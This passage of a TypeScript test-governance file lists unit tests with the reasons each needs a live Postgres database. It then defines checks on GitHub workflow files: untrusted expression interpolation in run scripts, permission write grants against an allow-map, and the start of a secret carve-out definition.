		"Its census legs read source and are pure, but the behavioural leg (GATE-24) mints a scratch dd234 profile and a scratch dd128 user, resolves a real principal carrying level 2 on (dd128, dd1725), and drives tool_propagate_component_data at that principal's own record to prove the refusal WORKS — an authorization decision may not rest on a source substring, and none of that exists without the suite database",
	],
	[
		'test/unit/client_idempotency_tripwire.test.ts',
		'Its structural legs are pure, but the end-to-end leg drives the real create door twice under one idempotency key and asserts the RECORD COUNT is unchanged — the only assertion that proves the server honours the key rather than merely receiving it — so it needs the suite database',
	],
	[
		'test/unit/export_gate_b_native.test.ts',
		'It drives the real get_export_grid handler as a principal resolved from dd128/dd234 rows against a record it mints with a dd153 project locator, and asserts what the export actually EMITTED — every refusal and the one authorized cell alike are statements about rows the projects filter selected, unobservable without the suite database',
	],
	[
		'test/unit/search_path_acl_native.test.ts',
		'It builds a multi-hop filter as a scoped principal and asserts both the generated SQL per join alias AND a behavioural hit/miss probe against records it writes, so the oracle-closing half cannot be evaluated without a live Postgres',
	],
	[
		'test/unit/frontier_class_native.test.ts',
		'The class probe writes the hidden record twice, once per sentinel, across all three frontier surfaces and compares the scoped answers byte-for-byte while requiring the admin pair to differ — it is entirely a statement about stored rows',
	],
	[
		'test/unit/csv_parser_conformance_native.test.ts',
		'The fixture table is pure, but the duplicate-section_id case and both door-refusal cases drive the real import_files handler against matrix_test — a row must be created, then updated, and read back — so the gate cannot run on a runner with no suite database',
	],
	[
		'test/unit/ingest_encoding_tripwire.test.ts',
		'It drives get_csv_files and import_files end to end with CP1252 bytes and reads the stored value back, so the conversion is proved on the record rather than on the decoder in isolation; without the suite database there is nothing to read back',
	],
	[
		'test/unit/write_lang_provenance_native.test.ts',
		'Every door in its derived census is exercised by writing a real record under a session data language and reading the stored slice lang back out of the matrix; the refusal cases assert no transaction was opened, which requires a live connection to observe',
	],
	[
		'test/unit/bulk_process_id_tripwire.test.ts',
		'It asserts what a bulk executor WROTE — that every Time Machine row carries a non-null bulk_process_id and that a failed dd800 mint leaves no orphan row — which is a statement about database rows and is unobservable without them',
	],
	[
		'test/unit/delete_inverse_lost_update_native.test.ts',
		'Its whole subject is a CROSS-CONNECTION lost update: it opens two Postgres sessions, holds one transaction open on the owner row and polls pg_blocking_pids until the delete is provably waiting on that lock, so there is nothing left of the gate without a live suite database — on a bare runner every case would fail at connect, not skip, and the invariant would be untestable rather than merely unrun',
	],
	[
		'test/unit/duplicate_record_dataframe_native.test.ts',
		'It builds a host record, its dataframe frame targets and a non-admin principal through the engine own write path and then duplicates them, asserting what the copied locators POINT AT across matrix tables; every assertion reads rows back out of the suite database, so the gate cannot run on the hosted tier',
	],
	[
		'test/unit/dataframe_delete_policy_native.test.ts',
		'It builds a scratch ontology situation (dd_ontology nodes) plus host, frame-target and portal-target records in the suite database, removes frames through the engine own write path on three doors and asserts what happened to the target ROWS and their Time Machine snapshots — including the commit-lane ordering inside a real outer transaction — so there is nothing to run without a live suite database',
	],
	[
		'test/unit/tm_lang_slice_restore_native.test.ts',
		'It materializes a scratch ontology (zztmlang) and multilingual records through saveComponentData, drives both Time-Machine restore doors and reads matrix_time_machine rows back as stored jsonb text to prove untouched languages survive byte-identical — all of it database state, none of it reachable without the suite Postgres',
	],
	[
		'test/unit/consultation_only_sections_tripwire.test.ts',
		'The engine-guard refusals resolve pre-DB but the readSection end-to-end leg and the ontology-backed permission/structure lookups query the suite Postgres, so the gate cannot run on the hosted tier',
	],
	[
		'test/unit/dbread_role_tripwire.test.ts',
		'Its entire subject is a database object — it connects AS the dedalo_test_ro role and fires zero-row write probes that Postgres must refuse with 42501; without a live suite DB every test skips (empirically verified DB_HOST=127.0.0.1 DB_PORT=1: 5 skip / 0 pass), so on the hermetic tier the gate would be 100% skip, i.e. vacuous — it runs on the DB tier, where test:db:setup step 5b has just ensured the role',
	],
	[
		'test/unit/error_taxonomy_tripwire.test.ts',
		'Legs A–C and E are pure tracked-source scans, but leg D needs the suite Postgres and would report an explicit SKIP forever on the hosted tier — putting the whole file there would silently drop the runtime-envelope leg, so it belongs on the DB tier (or needs a split)',
	],
	[
		'test/unit/external_degradation_tripwire.test.ts',
		'The derivation and import-refusal halves read the suite database’s ontology (test TLD nodes) through the postgres-backed resolver, so it needs the live suite DB even though it writes nothing',
	],
	[
		'test/unit/external_egress_tripwire.test.ts',
		'The adapter-shape tests are pure, but the sentinel-control legs resolve the test3 section’s api_config from dd_ontology through the live Postgres before the stubbed fetch ever runs',
	],
	[
		'test/unit/external_isolation_tripwire.test.ts',
		'The behavioural tests run fetchExternalRows against real ontology properties of section test3, so the closure both loads the postgres pool and issues live queries against the suite DB (fetch itself is stubbed, so no network)',
	],
	[
		'test/unit/external_search_target_tripwire.test.ts',
		'The frozen-copy half is credless but the ’real ontology’ describe must resolve the generic test61/test204 callers in the suite database and is deliberately red when it cannot, so the gate as a whole needs postgres',
	],
	[
		'test/unit/external_write_refusal_tripwire.test.ts',
		'It performs real matrix reads and a real scratch-record write/save round trip on the marked suite database — a genuine DB-tier gate that cannot run hosted',
	],
	[
		'test/unit/info_widget_registry_tripwire.test.ts',
		'The ontology-census test queries the shared dd_ontology table for every declared widget_name, so it needs the live matrix Postgres and cannot run on a bare runner',
	],
	[
		'test/unit/matrix_index_asset_policy_agreement.test.ts',
		'By design it creates indexes on and reads pg_get_indexdef from a live Postgres catalog — the signature-not-hand-writable rule cannot be checked without one',
	],
	[
		'test/unit/media_thumb_census_tripwire.test.ts',
		'Its assertions are pure path math and source scans (no query is ever issued — the media root is a marked tmpdir), but the dynamic posterframe.ts import drags the postgres pool module (and its DB config requirements) into the closure, which the hermetic criteria disqualify; splitting posterframeAbsolutePath out of the file_ops chain would make this gate hermetic',
	],
	[
		'test/unit/root_user_hidden_tripwire.test.ts',
		'Half the gate is the exemption direction — proving the direct-fetch paths still resolve the seeded root row from the suite database — so it cannot run without live postgres',
	],
	[
		'test/unit/sql_confinement_tripwire.test.ts',
		'The T1/T3/T4 halves are pure source scans, but the T3 behavioural half writes and queries scratch ontology rows in the live matrix Postgres, so the file as a whole cannot go hermetic without splitting the accessor-semantics tests out',
	],
	[
		'test/unit/temporal_instance_tripwire.test.ts',
		'Drives the real write door against the suite database’s test3 fixture, including a deliberate canary write to a scratch record, so a live Postgres with the suite fixture is required',
	],
	[
		'test/unit/test3_canonical_fixture.test.ts',
		'It restores, resets and snapshots the matrix_test table and matrix_counter in the live suite database — it is the DB fixture’s own gate and is meaningless without Postgres',
	],
	[
		'test/unit/test_db_marker_tripwire.test.ts',
		'The gate’s core proof is behavioural against the live suite database (delete-marker-in-transaction, real refusals, the retired installer bypass refused), so it is DB-bound by design',
	],
	[
		'test/unit/test_rag_db_tripwire.test.ts',
		'Its core proof is behavioural against TWO live databases: the guard is refused on the real suite matrix database (unmarked for the RAG law) and accepted once the real producer marks it inside a rolled-back transaction, and rule 4 asks the RAG POOL ITSELF for `current_database()` and drives a real write door on it — a vector-store guard proved by source alone would be exactly the kind of unverified claim it exists to replace',
	],
	[
		'test/unit/test_media_root_tripwire.test.ts',
		'Most legs are fs/source scans, but the ensureMediaKit refusal door must reach the suite Postgres for the test-database marker check before its media-root refusal fires, so the gate needs the DB tier (or that one door split out)',
	],
	[
		'test/unit/test_tld_ontology_gate.test.ts',
		'Tiers (c)/(d) are declared DATABASE tiers and query/round-trip dd_ontology and matrix tables on the suite DB; only tiers (a)/(b) are hermetic, so the file as a whole cannot go on the hosted tier without being split',
	],
	[
		'test/unit/tm_mode_retired_tripwire.test.ts',
		'Its final test’s dynamic import pulls the postgres pool module into the closure (no query is ever executed — pickReadSource only selects a function — so splitting that one test out or asserting the wiring from source would make the remainder hermetic), but as written the gate reaches the DB layer',
	],
	[
		'test/unit/render_class_native.test.ts',
		'Builds a zz scratch situation (dd_ontology rows + matrix_test records) on the SUITE database and saves through the real saveComponentData, which needs Postgres.',
	],
	[
		'test/unit/tools_cache_invalidation.test.ts',
		'Its reachability and registry-cache tests create, duplicate and delete real records in the suite database to observe cache invalidation end-to-end, so it requires the live matrix Postgres',
	],
	[
		'test/unit/slow_query_scope_native.test.ts',
		'It drives real statements (pg_sleep) on the pool, inside a transaction and on a reserved connection — in-process and in a spawned child carrying DEDALO_SLOW_QUERY_MS — and reads the resulting slow-query log, so it needs a live Postgres.',
	],
	[
		'test/unit/zzscale_corpus_native.test.ts',
		"Every leg builds 1,220 real matrix_test records through the engine's explicit-id write door and reads them back through getChildren / getChildrenRecursive / findInverseReferenceLocators / the ontology resolver and the trigger-derived matrix_string_search and matrix_relation_index tables, so the gate cannot run without a live suite Postgres carrying the dedalo_test_marker.",
	],
	[
		'test/unit/dataframe_contract_tripwire.test.ts',
		"Its normalizer and identity-predicate legs are pure, but the last describe drives the real dataframe doors against the generic test TLD's sections on the suite database — the frame is written and read back, and the deliberate test6100 target exemption is ASSERTED by asking the ontology what selectability contract that section declares — so with the port closed the behavioural half is red.",
	],
	[
		'test/unit/update_engine_atomic_native.test.ts',
		'Every leg runs the real data-update engine in ONE transaction on the suite Postgres maintenance pool (scratch dedalo_ts_test_upd_<pid> tables, advisory try-lock, pg_xact_status, pg_cancel_backend/pg_terminate_backend of its own backends), several in a child process with pinned pool sizes, so it cannot run without a live suite Postgres carrying the dedalo_test_marker.',
	],
	[
		'test/unit/update_descriptor_tripwire.test.ts',
		'Its truth-table half is pure, but every refusal is also asserted as an OUTCOME through updateVersion against the suite Postgres (query-tap count 0, a scratch INSERT that must stay absent), the non-vacuity legs run real steps on the maintenance pool, and the module-load leg loads catalog.ts in a child — with the port closed those legs are red.',
	],
	[
		'test/unit/statement_ceiling_scope_native.test.ts',
		'Its lexer and recorder truth tables are pure, but the pool legs drive real 57014s, acquire timeouts, reserved connections, session-state and transaction-control refusals and a shutdown cancel against the suite Postgres, in child processes with pinned DB_STATEMENT_TIMEOUT_MS / pool sizes — they need a live Postgres.',
	],
	[
		'test/unit/maintenance_door_unbounded_native.test.ts',
		'A child with a 300 ms ceiling holds a real conflicting lock on the suite Postgres and drives the widget door (backfill_search_stores, move_to_table on a zz* scratch section, the detached data-update job) plus a saturated maintenance pool, so the gate needs a live suite Postgres carrying the dedalo_test_marker.',
	],
	[
		'test/unit/optimize_concurrent_leftover_native.test.ts',
		'It builds a scratch table with a deliberately slow index on the suite Postgres, cancels a real REINDEX CONCURRENTLY mid-build and reads pg_index / pg_stat_progress_create_index, so it cannot run without a live Postgres.',
	],
	[
		'test/unit/db_asset_rebuild_atomic_native.test.ts',
		"It rebuilds constraints, triggers and indexes on scratch tables of the suite Postgres while holding a real lock on a blocker table, so its legs drive the maintenance pool's 55P03 lock timeout, a concurrent reader and pg_indexes / pg_constraint / pg_trigger reads, and its control runs the real rebuild_db_constraints / rebuild_db_indexes door; it cannot run without a live suite Postgres carrying the dedalo_test_marker.",
	],
	[
		'test/unit/alias_target_grammar_native.test.ts',
		'It builds its alias situation on the suite Postgres through upsertDdOntologyNode and plants hostile dd_ontology rows inside a sentinel-rolled-back transaction with the six grammar CHECKs dropped, so every leg reads the live resolver against a live dd_ontology; it cannot run without a live suite Postgres.',
	],
	[
		'test/unit/search_alias_sink_native.test.ts',
		'It builds one alias per builder family on matrix_test in the suite Postgres, runs real searches through them, and spawns a child bun that searches the same suite database with the alias module mocked, so both the hostile and the sink legs need a live suite Postgres.',
	],
	[
		'test/unit/dd_ontology_identifier_grammar_native.test.ts',
		'Its truth table is checked against raw INSERTs under the live dd_ontology CHECK constraints and against the write doors with those constraints dropped inside sentinel-rolled-back transactions, and it drives the archive restore plan and the recovery slice, so it cannot run without a live suite Postgres.',
	],
	[
		'test/unit/dd_ontology_grammar_migration_native.test.ts',
		'It executes migration 0013 and the ontology_identifiers reconcile (DELETE, rebuildOntology, ALTER TABLE VALIDATE CONSTRAINT) against planted dd_ontology and matrix_ontology rows inside sentinel-rolled-back transactions, so it cannot run without a live suite Postgres.',
	],
	[
		'test/unit/ontology_state_identifier_grammar_native.test.ts',
		"It seeds ontology source records into matrix_ontology and runs rebuildOntology, which rewrites the scratch tld's dd_ontology rows under the live grammar CHECKs, so it cannot run without a live suite Postgres.",
	],
	[
		'test/unit/diffusion_target_fence_native.test.ts',
		"It holds the publication-target advisory locks from second Postgres sessions, runs the real runner on the suite database's diffusion jobs/dd1758/ledger tables, spawns a runner child on a one- and two-connection pool, and publishes into the lane's suite MariaDB, so it needs a live suite Postgres (and the suite MariaDB the DB tier starts).",
	],
	[
		'test/unit/diffusion_resume_ledger_native.test.ts',
		"It crashes and resumes real publication runs (in-process and a SIGKILLed runner child) on the suite database's diffusion jobs, dd1758 and run-ledger tables, with test triggers planted on them, so it cannot run without a live suite Postgres.",
	],
	[
		'test/unit/diffusion_frontier_replay.test.ts',
		"Its cut-by-cut resume legs resolve the zzdif publication against the suite database's matrix records and replay a run ledger stored in the suite database's ledger table, and its manifest/paging legs read that table through SQL, so it needs a live suite Postgres.",
	],
	[
		'test/unit/diffusion_attach_scope_native.test.ts',
		"It enqueues real diffusion jobs on the suite database's jobs table through diffuseAction and resolves the ACL fixture's principals from matrix_users/matrix_profiles, so it cannot run without a live suite Postgres.",
	],
	[
		'test/unit/media_index_reconcile_fence_native.test.ts',
		'It models a runner batch holding the publication-target advisory lock from a second Postgres session while the media-index reconcile and rebuild doors run, so the exclusion it proves exists only on a live suite Postgres.',
	],
	[
		'test/unit/reconcile_scheduler_native.test.ts',
		'It defers the scheduled media-index reconcile by holding the publication-target advisory lock from a second Postgres session and asserts the re-armed run heals the marker store once that session releases it (and that arming inside a real transaction is refused), so the deferral it proves exists only on a live suite Postgres.',
	],
	[
		'test/unit/write_door_native.test.ts',
		'It drives the real declarative tool gate and the write-door primitives as principals minted in matrix_users/matrix_profiles/dd153 projects by authz_door_fixture, against records it builds through the engine, so every leg is a statement about stored grants and rows and cannot run without a live suite Postgres.',
	],
	[
		'test/unit/authz_door_matrix_native.test.ts',
		'Each cell runs a real door (dispatch handler, tool gate, MCP tool, agent door) as a fixture principal resolved from matrix_users/matrix_profiles against engine-built records and asserts the stored effect, so the matrix cannot be evaluated without a live suite Postgres.',
	],
	[
		'test/unit/agent_access_native.test.ts',
		'It logs fixture users into real sessions and drives every dd_mcp_api action through dispatchRqo; the tool grant it tests is a dd1067 locator on a profile row in the suite database, so it cannot run without a live suite Postgres.',
	],
	[
		'test/unit/tool_transcription_gate_native.test.ts',
		"It runs tool_transcription's handlers as fixture principals against engine-built test3 records and measures the stored transcript after a mid-poll revocation saved through the engine's own save door, so it cannot run without a live suite Postgres.",
	],
	[
		'test/unit/identify_vision_grant_native.test.ts',
		"The grant it tests is resolved by getUserTools from the fixture profiles' dd1067 locators in the suite database, and the handlers it drives read engine-built records, so it cannot run without a live suite Postgres.",
	],
	[
		'test/unit/mcp_record_door_native.test.ts',
		"It asserts the section table's row count and its row-id sequence around the MCP delete/duplicate/find_or_create doors, run as fixture principals, so the measure itself is the suite database's stored state.",
	],
	[
		'test/unit/obligation_ledger_native.test.ts',
		'Every case builds the zzot / zzoh observer fixtures on the suite database, drives a real restore, undelete, bulk revert, create, duplicate or delete door, and reads back the stored mirrors, relation_search and Time Machine rows after COMMIT; the ledger it tests drains through the transaction commit lane, which exists only on a live suite Postgres.',
	],
	[
		'test/unit/durable_observer_obligation_native.test.ts',
		'Its dd1604 matrix_pending_task rows are written INSIDE suite-Postgres save transactions and read back across rollback and savepoint; leg A crashes a real child process between COMMIT and drain and the boot legs spawn the real server on the suite database to replay them; leg F restores the committed seed into a scratch database and runs the real boot migration lane on it. None of it exists without a live suite Postgres.',
	],
	[
		'test/unit/media_files_info_lost_update_native.test.ts',
		'Its legs are two-connection interleaves on the suite database: a second session holds an uncommitted write on the zzmu row while the update_cache and files_info doors run, and the wait is proven by pg_blocking_pids and a real 55P03 lock timeout, so the lost update it gates cannot be reproduced without a live suite Postgres.',
	],
	[
		'test/unit/duplicate_record_media_verdict_native.test.ts',
		"It duplicates zzdm records it creates on the suite database (with the section's own counter, so the clone's id is known in advance) and reads back the clone's stored and Time Machine file_path values beside the files copied under the lane's marked media root, so every case needs the suite Postgres.",
	],
	[
		'test/unit/portal_locator_door_native.test.ts',
		'It mints scratch projects, profiles and users through the counter on the suite database, creates the host records it unlinks from, and measures every refusal on the stored portal and slot bytes and the Time Machine row count, so it cannot run without a live suite Postgres.',
	],
	[
		'test/unit/ai_spend_budget_native.test.ts',
		"It reads the master ontology's ledger and limit nodes from the suite database's dd_ontology, sets per-user and per-profile limits on fixture records, reserves and settles against the ledger section's rows (concurrent reservations racing on its row locks) and drives the metered doors as fixture users resolved from the suite database, so it cannot run without a live suite Postgres.",
	],
	[
		'test/unit/install_tld_provenance_native.test.ts',
		'It runs the installer CLI into a scratch Postgres database it creates (an admin role with CREATEDB), boots the real server on that install and fingerprints dd_ontology / matrix_ontology around the boot, so it cannot run without a live Postgres cluster.',
	],
	[
		'test/unit/ontology_registry_row_native.test.ts',
		"It mints scratch ontology35 registry rows through the engine's registry doors on the suite database, runs the import and rebuild doors over them (and over the suite's real lg row, snapshotted and restored) and reads every column back, so it cannot run without a live suite Postgres.",
	],
	[
		'test/unit/machine_name_outcome_native.test.ts',
		"It writes a zzmn scratch ontology situation (name nodes with decoy translations) into the suite database's dd_ontology and reads it back through the matrix-table resolver, the diffusion virtual tree, the rdf importer's engine reader and the label resolvers, so it cannot run without a live suite Postgres.",
	],
	[
		'test/unit/machine_name_native.test.ts',
		"It writes raw zzmp scratch ontology source records and two localontology0 override records into the suite database's matrix_ontology, rebuilds the tld through rebuildOntology and reads the derived dd_ontology columns back, so it cannot run without a live suite Postgres.",
	],
	[
		'test/unit/ontology_node_staged_config_native.test.ts',
		"It writes raw zzsg scratch ontology source records and allocator-minted localontology0 overrides into the suite database's matrix_ontology, saves them through the dd_core_api handler, MCP setField and a CSV import, and reads the dd_ontology projection back, so it cannot run without a live suite Postgres.",
	],
	[
		'test/unit/machine_name_classification_native.test.ts',
		'It reads every installed dd_ontology row of the suite database (the vendored release, the seed and the repo test fixtures) and checks the stored machine-name columns against the classification, so it cannot run without a live suite Postgres.',
	],
	[
		'test/unit/machine_name_rung_ratchet_native.test.ts',
		'It runs inspectOntology over every installed tld of the suite database and ratchets the legacy machine-name rungs the parse uses, so it cannot run without a live suite Postgres.',
	],
	[
		'test/unit/machine_name_reconcile_native.test.ts',
		"It writes raw zzmr scratch ontology source records into the suite database's matrix_ontology and drives the machine-name reconciles through the registry door and the package-import rewrite over them, comparing the stored bytes before and after, so it cannot run without a live suite Postgres.",
	],
	[
		'test/unit/ontology_dependencies_native.test.ts',
		"It writes scratch ontology35 registry rows and their stored hierarchy60 declarations on the suite database, then reads them back through the census, the manifest builder and the update's missing-dependency report, so it cannot run without a live suite Postgres.",
	],
	[
		'test/unit/install_hierarchy_dependencies_native.test.ts',
		'It writes scratch ontology35 registry rows declaring thesauri on the suite database and runs the install_hierarchies step over it, so it cannot run without a live suite Postgres.',
	],
	[
		'test/unit/change_plan_write_door_native.test.ts',
		"It installs the authz door fixture's scratch projects, profiles and users on the suite database, creates the record its plans address, and validates every plan through the write door's real permission and scope resolution, so it cannot run without a live suite Postgres.",
	],
	[
		'test/unit/import_create_door_native.test.ts',
		"It installs the authz door fixture's scratch projects, profiles and users on the suite database, runs the mapped and CSV importers as those users so they create (or are refused) real test3 records, and measures every refusal on the stored rows and the section's row count, so it cannot run without a live suite Postgres.",
	],
	[
		'test/unit/boot_marker_native.test.ts',
		'It spawns the REAL server (src/server.ts) supervised on a scratch socket and watches the boot marker appear before the socket binds and vanish once /health answers — a boot runs the schema migrations and /health pings the database, so it cannot run without a live suite Postgres.',
	],
	[
		'test/unit/install_ontology_door_native.test.ts',
		"It drives the installer's ontology door (stage + import through the update panel's shared lower layer) against the suite Postgres, serving its zz packages from a loopback ontology-master stand-in, and measures dd_ontology / matrix_ontology / registry / matrix_dd rows and their census around every case, so it cannot run without a live suite Postgres.",
	],
	[
		'test/unit/client_page_doors_native.test.ts',
		'It builds the zzpg situation on the suite database (host, referencing records, reader grants, the projects fixture) and drives the real read / get_relation_list, related_search and get_indexation_grid doors against those rows, counting the served records, the notices and the statements and rows the query tap saw — every assertion is a statement about stored rows, so it cannot run without a live suite Postgres.',
	],
	[
		'test/unit/search_related_page_window_native.test.ts',
		'It builds the zzpw situation (one host and five referencing records) on the suite database and asserts which page of those rows each sink window renders, or that it is refused, so it cannot run without a live suite Postgres.',
	],
	[
		'test/unit/related_scope_equivalence_native.test.ts',
		"It builds the zzrsq situation on the suite database (hosts, referencing records split across the reader's project and the second suite project, an unreadable referencing section, the ACL reader) and drives the real read / count doors against those rows, comparing the count with the paged walk and the probe and counting the statements and rows the query tap saw, so it cannot run without a live suite Postgres.",
	],
	[
		'test/unit/filter_projects_membership_native.test.ts',
		"It rewrites the ACL fixture reader's dd170 membership on the suite database (through the real save door and by direct SQL), restores it in finally, and asserts the projects datalist read back from matrix_projects, so it cannot run without a live suite Postgres.",
	],
	[
		'test/unit/filter_projects_scope_native.test.ts',
		'It resolves the ACL fixture principals from matrix_users / matrix_profiles, reads matrix_projects, and mints and sweeps one matrix_test record to drive the get_data facade, so it cannot run without a live suite Postgres.',
	],
	[
		'test/unit/term_by_tipo_label_guard.test.ts',
		'Its outcome legs build the zzlbl scratch TLD on the suite database (a model=label node, a plain one, a reused tipo flipped between models via upsertDdOntologyNode) and drive every guarded term resolver against those dd_ontology rows, so without a live suite Postgres the describe.if(DB_READY) skips all 25 resolver cases and only the census and seam legs run.',
	],
	[
		'test/unit/ontology_model_rules_native.test.ts',
		'It seeds ontology source records of a zz scratch tld into matrix_ontology, runs rebuildOntology and inspectOntology on the suite database and sweeps them, so it cannot run without a live suite Postgres.',
	],
	[
		'test/unit/ontology_model_rules_shipped_tripwire.test.ts',
		"It resolves every model tipo the vendored release names through the suite database's dd_ontology (the parser's projectModel rule: modelNameOf over readDdOntologyRow) and reads the component_iri / component_input_text model tipos from it, so it cannot run without a live suite Postgres.",
	],
	[
		'test/unit/datalist_projects_scope_native.test.ts',
		'It builds the zzdlp situation (a project-gated option section and its select) on the suite database, mints the ACL fixture identities and scratch dd128 users with dd170 / dd478 data, and runs the real option search per principal, so it cannot run without a live suite Postgres.',
	],
	[
		'test/unit/datalist_record_filter_native.test.ts',
		'It builds the zzdlr situation (owner, person, option and grouping sections with their records) on the suite database and drives the datalist build, the read door and the save echo against those rows, so it cannot run without a live suite Postgres.',
	],
	[
		'test/unit/security_cache_generation_native.test.ts',
		'Its in-transaction leg opens a real withTransaction on the suite Postgres for every security cache, and the runtime census LOADS every src/core/security module (some read the database at load), so it cannot run without a live suite Postgres.',
	],
	[
		'test/unit/secret_value_never_raw_native.test.ts',
		'It writes an Argon2 sentinel into the ACL fixture user and a scratch test3 record, then drives read_raw, every export format, the raw GET view and the SQO console against the suite Postgres, so it cannot run without a live suite Postgres.',
	],
	[
		'test/unit/data_cache_generation_native.test.ts',
		'Its outcome legs race real reads (hierarchy1, ontology35, dd1244 presets, the dd153 authorized projects) and an in-transaction read against the suite Postgres, so it cannot run without a live suite Postgres.',
	],
	[
		'test/unit/scope_records_native.test.ts',
		'It builds a zz situation with a projects filter and mints a project-scoped persona, then drives the record doors (record jobs, locks, widget data, activity metric, related references) through dispatch against the suite Postgres, so it cannot run without a live suite Postgres.',
	],
	[
		'test/unit/edge_routes_native.test.ts',
		"It drives EVERY door of the edge table through the real handleRequest, success AND refusal: /health answers only with a reachable database, the counters and environment views answer a ROOT session minted in the session store and resolved to a live Principal, and the refusals it measures are the doors' own (session, record-scope and ACL gates reading the suite database). A door that cannot reach its data answers a different refusal than the one the gate pins, so with the DB port closed the witness legs prove nothing about the header set each door's real answer carries",
	],
]);

/**
 * Rule 7d's matcher: every expression of every `run:` SCRIPT (read from the parsed workflow,
 * so a quoted key, a flow-form step and an expression over several lines are seen too) that
 * names an input, `github.event`, a secret, or a job/step output — anywhere in it, in any
 * case, by dot or by bracket. A job/step's own result word is GitHub's, not an output.
 */
function runInterpolations(src: string): string[] {
	const result = /\b(?:needs|steps)\.[\w-]+\.(?:result|outcome|conclusion)\b/gi;
	const untrusted = /\b(?:inputs|secrets|needs|steps)\b|\bgithub\b(?!\.(?!event\b|head_ref\b)\w)/i;
	return valuesOfKey(parseWorkflow(src), 'run')
		.flatMap(expressions)
		.filter((expression) => untrusted.test(expression.replace(result, '')))
		.map((expression) => expression.trim().slice(0, 90));
}

/** A workflow's `jobs:` section split into `id → block` (2-space job keys). */
function jobBlocks(src: string): Map<string, string> {
	const blocks = new Map<string, string>();
	const at = src.search(/^jobs:/m);
	if (at === -1) return blocks;
	for (const block of src
		.slice(at)
		.split(/\n(?= {2}[A-Za-z0-9_-]+:\s*$)/m)
		.slice(1)) {
		const id = block.match(/^\s*([A-Za-z0-9_-]+):/)?.[1];
		if (id !== undefined) blocks.set(id, block);
	}
	return blocks;
}

/** The holder name of the workflow-wide token in rule 7b's grants and allow-map. */
const TOP_LEVEL = '(top-level)';

/**
 * Every write scope a workflow token may hold (rule 7b, RCY-404), keyed
 * `<workflow> <holder> <scope>` — holder = a job id, or `(top-level)` for the
 * workflow-wide token every job inherits. EXACT: the corpus's write grants must
 * equal these keys, so a new write grant is red until it is listed here with its
 * reason, and a removed one is red until its line goes. `write-all` and
 * `contents: write` have no entry and can have none: the checker refuses them before
 * the map is consulted.
 */
const WRITE_SCOPE_ALLOWANCES: Readonly<Record<string, string>> = {
	'.github/workflows/ci-image.yml build packages':
		'pushes the per-arch CI image (by digest) to ghcr.io',
	'.github/workflows/ci-image.yml merge packages':
		'assembles and pushes the multi-arch manifest list (`buildx imagetools create`) to ghcr.io',
	'.github/workflows/codeql.yml (top-level) security-events':
		'uploading code-scanning alerts IS the one job’s output',
	'.github/workflows/image-release.yml build packages':
		'pushes each arch’s release image to the staging repository before the smoke test',
	'.github/workflows/image-release.yml publish packages':
		'carbon-copies the smoked digest to the release tags and attaches signatures',
	'.github/workflows/image-release.yml publish id-token':
		'cosign KEYLESS signing — the OIDC token is the signing identity (Rekor)',
	'.github/workflows/nightly.yml report issues':
		'opens, updates or closes the ci-nightly issue; runs no repository code (rule 7c)',
};

/**
 * Every `permissions` grant in a workflow, attributed to its holder: `(top-level)` for
 * the workflow-wide key, else the job id — read from the PARSED workflow
 * (Bun.YAML.parse), so the census sees exactly the keys GitHub sees, whatever their
 * spelling (`permissions:`, `"permissions":`, `permissions :`, `? permissions`, an
 * alias `*p`). Every `jobs.<id>` is a holder, a reusable-workflow call (`uses:`)
 * included: its `permissions` caps the token the called workflow runs with. A grant is
 * `write-all` / `read-all` (the scalar forms, scope `*`) or `<scope>: <level>` (a
 * mapping). Anything this reader does not interpret — an unparseable file, a non-map
 * workflow / `jobs` / job, an expression, an unknown level, a null or a non-string /
 * non-map value — is a FAULT, never a skip: an unread value is exactly where a write
 * would hide. A DUPLICATE key parses last-wins here; GitHub refuses the workflow
 * (`'permissions' is already defined`), so it never runs with either value.
 */
function permissionGrants(src: string): {
	grants: Array<{ holder: string; scope: string; level: string }>;
	faults: string[];
} {
	const grants: Array<{ holder: string; scope: string; level: string }> = [];
	const faults: string[] = [];
	const isMap = (v: unknown): v is Record<string, unknown> =>
		typeof v === 'object' && v !== null && !Array.isArray(v);
	const read = (holder: string, value: unknown): void => {
		if (value === 'write-all' || value === 'read-all') {
			grants.push({ holder, scope: '*', level: value });
		} else if (isMap(value)) {
			for (const [scope, level] of Object.entries(value)) {
				if (/^[a-z-]+$/.test(scope) && (level === 'read' || level === 'write' || level === 'none'))
					grants.push({ holder, scope, level });
				else
					faults.push(
						`${holder}: unreadable permissions entry '${scope}: ${JSON.stringify(level)}'`,
					);
			}
		} else {
			faults.push(
				`${holder}: unreadable permissions value ${JSON.stringify(value) ?? 'undefined'}`,
			);
		}
	};
	let doc: unknown;
	try {
		doc = Bun.YAML.parse(src);
	} catch (error) {
		return { grants, faults: [`unparseable workflow — ${(error as Error).message}`] };
	}
	if (!isMap(doc)) return { grants, faults: ['the workflow is not a mapping'] };
	if (Object.hasOwn(doc, 'permissions')) read(TOP_LEVEL, doc.permissions);
	if (!Object.hasOwn(doc, 'jobs')) return { grants, faults };
	if (!isMap(doc.jobs)) return { grants, faults: [...faults, '`jobs` is not a mapping'] };
	for (const [id, job] of Object.entries(doc.jobs)) {
		if (!isMap(job)) faults.push(`${id}: the job is not a mapping`);
		else if (Object.hasOwn(job, 'permissions')) read(id, job.permissions);
	}
	return { grants, faults };
}

/**
 * Rule 7b over one workflow: refuses `write-all` and `contents: write` at ANY level,
 * every unreadable block, and every write scope `allowed` does not name for that
 * (workflow, holder). Returns the faults and the write keys it saw (for the exact
 * allow-map comparison).
 */
function blanketWriteFaults(
	rel: string,
	src: string,
	allowed: Readonly<Record<string, string>> = WRITE_SCOPE_ALLOWANCES,
): { faults: string[]; writes: string[] } {
	const { grants, faults: unread } = permissionGrants(src);
	const faults = unread.map((f) => `${rel} ${f}`);
	const writes: string[] = [];
	for (const { holder, scope, level } of grants) {
		if (level === 'write-all') faults.push(`${rel} ${holder}: permissions grants write-all`);
		else if (level !== 'write') continue;
		else if (scope === 'contents')
			faults.push(`${rel} ${holder}: contents: write — push rights for a job that reads`);
		else {
			const key = `${rel} ${holder} ${scope}`;
			writes.push(key);
			if (!(key in allowed))
				faults.push(`${key}: write — not in WRITE_SCOPE_ALLOWANCES (add it with its reason)`);
		}
	}
	return { faults, writes };
}

/**
 * The workflows that may reference a secret (rule 11), each with the environment that must
 * guard it, the job it is confined to (null = any job declaring that environment), the
 * names it may use, and the triggers it may never have — or, with `onlyTriggers`, the
 * ONLY ones it may have. Two rows, each argued in the rule's comment; a third is a
 * deliberate edit of this gate.
 */
interface SecretCarveOut {
	workflow: string;
	environment: string;
	job: string | null;
	declared: readonly string[];
